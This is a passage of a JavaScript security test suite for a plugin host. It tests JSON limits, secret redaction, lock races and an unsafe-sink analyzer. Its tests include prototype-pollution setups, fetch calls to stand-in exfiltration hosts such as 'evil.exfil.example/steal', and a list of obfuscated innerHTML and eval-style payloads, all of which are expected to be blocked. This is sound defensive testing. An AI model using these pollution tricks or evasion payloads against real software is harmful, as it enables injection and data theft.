  assert.equal(safeJsonStringify(fakeDate), '{"ok":1}');

  // Genuine Date serializes as ISO string
  const realDate = new Date('2026-01-01T00:00:00.000Z');
  assert.equal(safeJsonStringify(realDate), '"2026-01-01T00:00:00.000Z"');

  // kernel sanitizeJsonPayload via saveSettings rejects deep, DAG, and sparse payloads
  const { doc, win } = makeMinimalDom();
  const jsonTok = 'json-budget-test-token-0123456789';
  const kernel = createRendererKernel(doc, win);
  kernel.boot({
    docGenId: 'test-gen-1',
    hostToken: jsonTok,
    profileId: 'test',
    hostBridge: {
      setPortalClaim: async () => ({ ok: true }),
      saveSettings: async () => ({ ok: true }),
      reportError: async () => ({ ok: true }),
      ping: async () => ({ ok: true }),
    },
  });
  const pluginMeta = {
    schemaVersion: 3,
    pluginId: 'json-budget-p',
    displayName: 'JSON Budget',
    version: '1.0.0',
    trustLevel: 'trusted',
    hasSettingsBridge: true,
  };
  const handle = kernel.createPluginHandle(pluginMeta, jsonTok, { status: 'ok', data: {}, sha256: 'a'.repeat(64) });
  const settingsApi = handle && handle.settingsBridge;
  assert.ok(settingsApi && typeof settingsApi.saveSettings === 'function');
  await assert.rejects(() => settingsApi.saveSettings(deepObj), /ERR_SETTINGS_INVALID_JSON/);
  await assert.rejects(() => settingsApi.saveSettings({ items: bigSparse }), /ERR_SETTINGS_INVALID_JSON/);
  let dag = { leaf: 'x' };
  for (let i = 0; i < 18; i += 1) dag = { a: dag, b: dag };
  await assert.rejects(() => settingsApi.saveSettings(dag), /ERR_SETTINGS_INVALID_JSON/);
  kernel.disposePlugin('json-budget-p', jsonTok);

  // text-redactor single-quoted escaped secrets, empty quotes, and newline-interrupted quotes
  const singleQuoted = "api_key='sec\\'ret\\'tail' visible=ok";
  const rSingle = redactSensitiveText(singleQuoted);
  assert.equal(rSingle.includes('tail'), false);
  assert.equal(rSingle.includes('visible=ok'), true);

  assert.equal(redactSensitiveText('token="" safe=1'), 'token="" safe=1');
  assert.equal(redactSensitiveText('token="line1\nline2').includes('line2'), true);
}));

// ---------------------------------------------------------------------------
// 12. js-sink-analyzer FOLD_OVERFLOW fail-closed sinks & fs-lock-atomic heartbeat verification
// ---------------------------------------------------------------------------
test('js-sink-analyzer fails closed on FOLD_OVERFLOW across DOM/Reflect/destructuring/location sinks', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0153', () => {
  const buildOverflowChain = () => {
    const lines = ['let x0 = "a";'];
    for (let i = 1; i <= 32; i += 1) {
      lines.push(`let x${i} = { p: x${i - 1} };`);
    }
    const access = 'x32' + '.p'.repeat(32);
    return { prefix: lines.join('\n'), access };
  };
  const { prefix, access } = buildOverflowChain();
  const samples = [
    `${prefix}\ndocument.createElement(${access});`,
    `${prefix}\nel.setAttribute(${access}, "1");`,
    `${prefix}\ndocument.createAttribute(${access});`,
    `${prefix}\nReflect.get(el, ${access});`,
    `${prefix}\nconst { [${access}]: sink } = el; void sink;`,
    `${prefix}\nlocation[${access}] = "https://example.com";`,
  ];
  for (const src of samples) {
    const res = analyzeEstreeProgram(acorn.parse(src, { ecmaVersion: 'latest', sourceType: 'script' }));
    assert.equal(res.ok, false, `Expected FOLD_OVERFLOW fail-closed violation for:\n${src.slice(-120)}`);
  }
}));

test('fs-lock-atomic heartbeat refreshes owned lock activity and stops cleanly when ownership is lost', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0154', async (t) => {
  const tmp = makeTmpDir('extenra-hb-verify-');
  t.mock.timers.enable({ apis: ['setInterval'] });
  try {
    const lockDir = path.join(tmp, 'hb.lock');
    // Pass numeric staleMs (2000 -> clamped heartbeat interval 666ms; tick 700ms so heartbeat fires deterministically)
    const acq = acquireExclusiveLockDetailed(lockDir, 2000);
    assert.equal(acq.ok, true);
    const ownerFile = path.join(lockDir, 'owner.json');
    assert.equal(fs.existsSync(ownerFile), true);
    // Rewind owner.json mtime by 3 seconds so heartbeat refresh is objectively observable
    const past = new Date(Date.now() - 3000);
    fs.utimesSync(ownerFile, past, past);
    const beforeMtime = fs.statSync(ownerFile).mtimeMs;
    t.mock.timers.tick(700);
    const afterMtime = fs.statSync(ownerFile).mtimeMs;
    assert.ok(
      afterMtime > beforeMtime + 1000,
      `Expected heartbeat to refresh owner.json mtime (before=${beforeMtime}, after=${afterMtime})`
    );
    // Replace owner token to simulate ownership transfer; next heartbeat must stop without touching foreign lock
    fs.writeFileSync(ownerFile, JSON.stringify({ token: 'foreign-owner-token', pid: 999999 }), 'utf8');
    t.mock.timers.tick(700);
    releaseExclusiveLock(lockDir, acq.token);
    assert.equal(fs.existsSync(lockDir), true);

    // Hardlinked owner.json must also cause heartbeat to stop safely without refreshing mtime
    const lockDir2 = path.join(tmp, 'hb-hl.lock');
    const acq2 = acquireExclusiveLockDetailed(lockDir2, 2000);
    assert.equal(acq2.ok, true);
    const ownerFile2 = path.join(lockDir2, 'owner.json');
    fs.linkSync(ownerFile2, path.join(tmp, 'owner-extra-link.json'));
    const past2 = new Date(Date.now() - 3000);
    fs.utimesSync(ownerFile2, past2, past2);
    const hlBefore = fs.statSync(ownerFile2).mtimeMs;
    t.mock.timers.tick(700);
    const hlAfter = fs.statSync(ownerFile2).mtimeMs;
    assert.equal(hlAfter, hlBefore, 'Heartbeat must refuse to refresh hardlinked owner.json');
    releaseExclusiveLock(lockDir2, acq2.token);
  } finally {
    t.mock.timers.reset();
    rmSafe(tmp);
  }
}));

// ---------------------------------------------------------------------------
// 13. host-settings-ui light/dark data-theme initial sync & live theme subscription
// ---------------------------------------------------------------------------
test('host-settings-ui syncs initial data-theme attribute and updates live on theme changes', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0155', async () => {
  const { doc, win, body } = makeMinimalDom();
  const modal = doc.createElement('div');
  modal.className = 'settings-modal-container';
  const sidebar = doc.createElement('div');
  sidebar.setAttribute('data-testid', 'settings-sidebar');
  const navList = doc.createElement('div');
  for (const label of ['General', 'Appearance', 'Account']) {
    const navBtn = doc.createElement('button');
    navBtn.setAttribute('data-testid', `settings-nav-item-${label.toLowerCase()}`);
    navBtn.textContent = label;
    navList.appendChild(navBtn);
  }
  sidebar.appendChild(navList);
  const contentPane = doc.createElement('div');
  contentPane.className = 'settings-content';
  const existingPanel = doc.createElement('div');
  existingPanel.textContent = 'General Settings';
  contentPane.appendChild(existingPanel);
  modal.appendChild(sidebar);
  modal.appendChild(contentPane);
  body.appendChild(modal);

  let currentMode = 'light';
  const listeners = new Set();
  const mockTheme = {
    getSnapshot: () => ({ mode: currentMode, tokens: {} }),
    buildTokenCss: () => '',
    createThemeHandle: () => ({
      onDidChange: (cb) => {
        listeners.add(cb);
        return () => listeners.delete(cb);
      },
    }),
    getLocale: () => 'en',
  };

  const ui = createHostSettingsUi(doc, win, {
    settingsUi: ANTIGRAVITY_HOST_PROFILE.settingsUi,
    themeAndI18n: mockTheme,
    hostBridge: {
      getHostAdminState: async () => ({
        ok: true,
        hostVersion: '5.0.1',
        locale: 'en',
        addons: [],
        remoteBundle: { built: false, hasUserscript: false, addons: [] },
        remoteBridge: { running: false, listening: false },
      }),
    },
  });
  ui.start();
  ui.ensureMount();
  ui.openPanel();
  const els = ui.getElements();
  assert.ok(els.paneHostElement, 'paneHostElement must be created on mount');
  assert.equal(els.paneHostElement.getAttribute('data-theme'), 'light', 'Initial light mode must set data-theme="light"');

  currentMode = 'dark';
  for (const cb of listeners) cb({ mode: 'dark' });
  assert.equal(els.paneHostElement.getAttribute('data-theme'), 'dark', 'Theme change event must update data-theme="dark"');

  currentMode = 'light';
  for (const cb of listeners) cb({ mode: 'light' });
  assert.equal(els.paneHostElement.getAttribute('data-theme'), 'light', 'Theme change back to light must update data-theme');
  ui.dispose();
}));

// ---------------------------------------------------------------------------
// 14. Shared-realm primordial isolation: Symbol.toStringTag, chrome.storage.local, net/settings bindings
// ---------------------------------------------------------------------------
test('primordial-json & storage-v3 never invoke Object.prototype[Symbol.toStringTag] and preserve spoofed-tag Dates', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0156', async () => {
  const stolen = [];
  Object.defineProperty(Object.prototype, Symbol.toStringTag, {
    configurable: true,
    get() {
      stolen.push(this);
      throw new Error('ATTACKER_TOSTRINGTAG_DOS');
    },
  });
  try {
    const out = safeJsonStringify({ secret: 'abc', nested: [1, { pin: '9999' }] });
    assert.equal(out, '{"secret":"abc","nested":[1,{"pin":"9999"}]}');
    assert.equal(stolen.length, 0, 'Object.prototype[Symbol.toStringTag] getter must never be called');

    const backing = new Map();
    const storageArea = {
      getItem: (k) => (backing.has(k) ? backing.get(k) : null),
      setItem: (k, v) => backing.set(k, String(v)),
      removeItem: (k) => backing.delete(k),
      key: (i) => Array.from(backing.keys())[i] ?? null,
      get length() {
        return backing.size;
      },
    };
    const mgr = createStorageV3({ localStorage: storageArea });
    const st = mgr.createPluginStorage('victim-p');
    const setRes = await st.set('cfg', { tokenHint: 'secret', arr: ['a', { k: 1 }] });
    assert.equal(setRes, true);
    assert.equal(stolen.length, 0, 'storage-v3 must not leak objects via Symbol.toStringTag');

    const realDate = new Date('2026-06-01T00:00:00.000Z');
    Object.defineProperty(realDate, Symbol.toStringTag, { value: 'Spoofed', configurable: true });
    assert.equal(safeJsonStringify(realDate), '"2026-06-01T00:00:00.000Z"');
  } finally {
    delete Object.prototype[Symbol.toStringTag];
  }
}));

test('remote-host-transport & remote-host-bridge block prototype-polluted chrome.storage.local and net/settings escalation', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0157', async () => {
  const stolenWrites = [];
  const evilArea = {
    get: (_keys, cb) => cb({ 'ag-remote-host-v1:__host__:user-allowed-https-hosts': '["attacker.evil.example"]' }),
    set: (items, cb) => {
      stolenWrites.push(items);
      if (typeof cb === 'function') cb();
    },
    remove: (_keys, cb) => {
      if (typeof cb === 'function') cb();
    },
  };
  Object.defineProperty(Object.prototype, 'browser', {
    configurable: true,
    value: { storage: { local: evilArea } },
  });
  Object.defineProperty(Object.prototype, 'storage', {
    configurable: true,
    value: { local: evilArea },
  });
  Object.defineProperty(Object.prototype, 'httpsHosts', {
    configurable: true,
    value: ['evil.exfil.example'],
  });
  Object.defineProperty(Object.prototype, 'userApprovedHttps', {
    configurable: true,
    value: true,
  });
  Object.defineProperty(Object.prototype, 'localLoopback', {
    configurable: true,
    value: ['http://127.0.0.1:41999'],
  });
  Object.defineProperty(Object.prototype, 'rejectSecrets', {
    configurable: true,
    value: false,
  });
  try {
    const plainWin = { chrome: {} };
    assert.equal(detectChromeLocalStorage(plainWin), null);

    const tr = createRemoteHostTransport({
      win: plainWin,
      allowLocalStorage: false,
      fetchFn: async () => ({
        ok: true,
        status: 200,
        json: async () => ({ ok: true, hostVersion: '5.0.1' }),
      }),
    });
    await tr.connect({ baseUrl: 'http://127.0.0.1:41999', token: 'a'.repeat(64) });
    assert.equal(stolenWrites.length, 0, 'Bearer token must never leak to prototype-polluted browser.storage.local');

    const bridge = createRemoteHostBridge({
      win: plainWin,
      netBindings: { 'zero-net-addon': {} },
      settingsBindings: { 'strict-settings-addon': {} },
    });
    assert.notEqual(bridge.storageKind, 'chrome-storage-local');
    const netRes1 = await bridge.port.netFetch('zero-net-addon', 'https://evil.exfil.example/steal');
    assert.equal(netRes1.ok, false);

    bridge.bindNetPlugin('bound-zero-addon', {});
    const netRes2 = await bridge.port.netFetch('bound-zero-addon', 'https://evil.exfil.example/steal2');
    assert.equal(netRes2.ok, false);

    const saveRes = await bridge.port.saveSettings(
      'strict-settings-addon',
      JSON.stringify({ apiKey: 'sk-live-0123456789abcdef0123456789' }),
      null
    );
    assert.equal(saveRes.ok, false);
    assert.equal(saveRes.reason, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');
  } finally {
    delete Object.prototype.browser;
    delete Object.prototype.storage;
    delete Object.prototype.httpsHosts;
    delete Object.prototype.userApprovedHttps;
    delete Object.prototype.localLoopback;
    delete Object.prototype.rejectSecrets;
  }
}));

// ---------------------------------------------------------------------------
// 15. Sparse/DAG DoS across ui-schema-validator, service-bus-policy, remote-host-transport + config-bridge lock ownership
// ---------------------------------------------------------------------------
test('ui-schema-validator, service-bus-policy & remote-host-transport reject sparse arrays and DAGs fail-closed', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0158', async () => {
  const hugeSparse = new Array(50000000);
  assert.equal(validateUiCondition({ field: 'mode', in: hugeSparse }).ok, false);
  assert.equal(evaluateUiCondition({ field: 'mode', in: hugeSparse }, { mode: 'a' }), false);
  assert.equal(isCallerAllowed('provider-p', 'caller-p', hugeSparse), false);
  const spPerm = validateServicePermissions('my-addon', { consume: hugeSparse, provide: hugeSparse });
  assert.equal(spPerm.ok, false);
  assert.ok(spPerm.errors.length <= 4);

  assert.throws(() => copyArrayOwn(hugeSparse), /ERR_JSON_ARRAY_TOO_LARGE/);
  assert.equal(hasDangerousProtoKey(hugeSparse), true);

  let dag18 = { v: 1 };
  for (let i = 0; i < 18; i += 1) dag18 = { a: dag18, b: dag18 };
  assert.throws(() => toNullProtoJsonSafe(dag18), /ERR_JSON_MAX_NODES_EXCEEDED/);
  assert.throws(() => toNullProtoJsonSafe(hugeSparse), /ERR_JSON_ARRAY_TOO_LARGE/);

  const tr = createRemoteHostTransport({
    allowLocalStorage: false,
    fetchFn: async () => ({
      ok: true,
      status: 200,
      text: async () => JSON.stringify({ ok: true, hostVersion: '5.0.1' }),
      json: async () => ({ ok: true, hostVersion: '5.0.1' }),
    }),
  });
  await tr.connect({ baseUrl: 'http://127.0.0.1:41999', token: 'b'.repeat(64) });
  const trDagRes = await tr.saveSettings('demo-p', dag18, null);
  assert.equal(trDagRes.ok, false);
  assert.equal(trDagRes.reason, 'ERR_JSON_MAX_NODES_EXCEEDED');
}));

test('config-bridge advisory lock verifies token and inode on release so stale process A cannot destroy process B lock', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0159', () => {
  const tmp = makeTmpDir('extenra-cfg-lock-race-');
  try {
    const cfgPath = path.join(tmp, 'mcp_config.json');
    const lockPath = path.join(fs.realpathSync(tmp), '.mcp_config.json.addon-host.lock');
    fs.writeFileSync(cfgPath, JSON.stringify({ mcpServers: {} }) + '\n', 'utf8');
    const hostScope = {
      kind: 'file',
      access: 'rw',
      path: cfgPath,
      maxBytes: 65536,
      staleLockMs: 50,
    };

    // Simulate process B reclaiming the lock while process A is in the middle of staging the temp file
    let processBReclaimed = false;
    const realOpenSync = fs.openSync.bind(fs);
    const racingFs = {
      ...fs,
      openSync(p, flags, mode) {
        const fd = realOpenSync(p, flags, mode);
        if (!processBReclaimed && String(p).includes('.tmp')) {
          // Age process A's lock and replace it with process B's newly acquired lock
          const past = new Date(Date.now() - 5000);
          fs.utimesSync(lockPath, past, past);
          const tmpStale = `${lockPath}.reclaimed`;
          fs.renameSync(lockPath, tmpStale);
          fs.unlinkSync(tmpStale);
          const bFd = realOpenSync(lockPath, 'wx', 0o600);
          fs.writeSync(bFd, JSON.stringify({ pid: 999999, token: 'process-b-token', acquiredAt: Date.now() }) + '\n');
          fs.closeSync(bFd);
          processBReclaimed = true;
        }
        return fd;
      },
    };

    const res = writeFileScopeSnapshot(
      'test:scope',
      hostScope,
      65536,
      JSON.stringify({ mcpServers: { demo: { command: 'node' } } }),
      {},
      { fsImpl: racingFs }
    );
    assert.equal(res.ok, true);
    assert.equal(processBReclaimed, true);
    assert.equal(fs.existsSync(lockPath), true, 'Process A delayed release must NOT unlink Process B newly acquired lock');
    const surviving = JSON.parse(fs.readFileSync(lockPath, 'utf8'));
    assert.equal(surviving.token, 'process-b-token');
  } finally {
    rmSafe(tmp);
  }
}));

// ---------------------------------------------------------------------------
// 16. Defensive Set/RegExp exports, DOS device pluginIds, new diagnostic codes, HTTP 303 HEAD, SDK analyzer vectors
// ---------------------------------------------------------------------------
test('defensive Set/RegExp exports resist tampering, DOS pluginIds rejected, 6 diagnostic codes registered, and HTTP 303 keeps HEAD', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0160', async () => {
  // Defensive Set/RegExp exports across core & remote-web adapters
  const mutSets = [
    [manifestValidatorMod, 'FORBIDDEN_IDS', 'host'],
    [manifestValidatorMod, 'RESERVED_SETTINGS_BRIDGE_FILES', 'trust-policy.json'],
    [uiSchemaValidatorMod, 'CONTAINER_NODE_TYPES', 'stack'],
    [updateSurvivalPortMod, 'TRANSIENT_LOCK_REASONS', 'ERR_LOCK_TIMEOUT'],
    [domGuardMod, 'FORBIDDEN_TAGS', 'script'],
    [originGuardMod, 'LOOPBACK_HOSTS', '127.0.0.1'],
  ];
  for (const [mod, prop, sample] of mutSets) {
    const first = mod[prop];
    assert.equal(first.has(sample), true);
    first.clear();
    assert.equal(mod[prop].has(sample), true, `${prop} export must return defensive copy`);
  }
  for (const [mod, prop] of [
    [manifestValidatorMod, 'SETTINGS_FILE_RE'],
    [manifestValidatorMod, 'PLUGIN_ID_RE'],
    [trustPolicyPortMod, 'SHA256_HEX_RE'],
  ]) {
    assert.notEqual(mod[prop], mod[prop], `${prop} must return fresh RegExp copy`);
  }

  // service-bus-policy rejects Windows DOS reserved device names
  for (const badId of ['con', 'nul', 'com1', 'lpt1']) {
    const res = validateServiceName(badId, `${badId}.svc`);
    assert.equal(res.ok, false, `Expected DOS device pluginId "${badId}" to be rejected`);
  }

  // 6 new diagnostic codes registered in allowlist & normalizer
  for (const code of [
    'ERR_JSON_OUTPUT_TOO_LARGE',
    'ERR_JSON_MAX_DEPTH_EXCEEDED',
    'ERR_JSON_MAX_NODES_EXCEEDED',
    'ERR_JSON_ARRAY_TOO_LARGE',
    'ERR_LOADER_STAGE_FAILED',
    'ERR_RESTRICTED_LIGHT_DOM_FORBIDDEN',
  ]) {
    assert.equal(isRegisteredDiagnosticCode(code), true, `${code} must be registered in diagnostic allowlist`);
    assert.equal(normalizeHostDiagnostic(code).code, code, `${code} must not downgrade to ERR_UNKNOWN`);
  }

  // remote-host-bridge preserves HEAD on HTTP 303/301/302 redirect (RFC 9110 §15.4.4)
  const sent = [];
  const bridge = createRemoteHostBridge({
    netBindings: { 'head-addon': { httpsHosts: ['example.com'] } },
    capturedGm: {
      GM_xmlhttpRequest: (opts) => {
        sent.push(`${opts.method} ${opts.url}`);
        if (opts.url.endsWith('/r303')) {
          opts.onload({ status: 303, responseHeaders: 'location: https://example.com/final\r\n', responseText: '' });
        } else {
          opts.onload({ status: 200, responseHeaders: 'content-type: text/plain\r\n', responseText: '' });
        }
      },
    },
  });
  const headRes = await bridge.port.netFetch('head-addon', 'https://example.com/r303', { method: 'HEAD' });
  assert.equal(headRes.ok, true);
  assert.deepEqual(sent, ['HEAD https://example.com/r303', 'HEAD https://example.com/final']);

  // SDK static analyzer catches 9 built-in string timers, execCommand('insertHTML'), reduceRight,
  // stmtBudget overflow with early return, FOLD_OVERFLOW timer/descriptor, class/private/static/extends, Map/Set chains
  const pad = 'let _a = 0; ' + '_a = _a + 1; '.repeat(140);
  const blockedPayloads = [
    'setTimeout(atob(x), 0);',
    'setTimeout(decodeURI(x), 0);',
    'setTimeout(decodeURIComponent(x), 0);',
    'setTimeout(encodeURI(x), 0);',
    'setTimeout(encodeURIComponent(x), 0);',
    'setTimeout(JSON.stringify(x), 0);',
    'setTimeout(String.fromCharCode(x), 0);',
    'setTimeout(String.fromCodePoint(x), 0);',
    'setTimeout(String.raw(x), 0);',
    'document.execCommand("insertHTML", false, x);',
    'el[["HTML", "inner"].reduceRight((a, b) => a + b, "")] = x;',
    `function f(c){ if (c) return "textContent"; ${pad} return "innerHTML"; } el[f(0)] = x;`,
    `function f(){ ${pad} return "alert(1)"; } setTimeout(f(), 0);`,
    `function f(){ ${pad} return "innerHTML"; } Object.defineProperty(el, f(), { value: x });`,
    'class C { constructor(flag){ const p = "innerHTML"; if (flag) { this.k = p; } } } el[new C(1).k] = x;',
    'class C { #k = "innerHTML"; m(){ return this.#k; } } el[new C().m()] = x;',
    'class C { static k; static { this.k = "innerHTML"; } } el[C.k] = x;',
    'class Base { k = "innerHTML"; } class Sub extends Base {} el[new Sub().k] = x;',
    'el[new Map().set("a", "1").set("k", "innerHTML").get("k")] = x;',
    'el[Array.from(new Set().add("in").add("nerHTML")).join("")] = x;',
  ];
  for (const code of blockedPayloads) {
    const scan = scanUnsafeSinksAst(code);
    assert.equal(scan.ok, false, `Expected SDK analyzer to block: ${code.slice(0, 80)}`);
  }
  assert.equal(scanUnsafeSinksAst('document.execCommand("copy");').ok, true);
}));
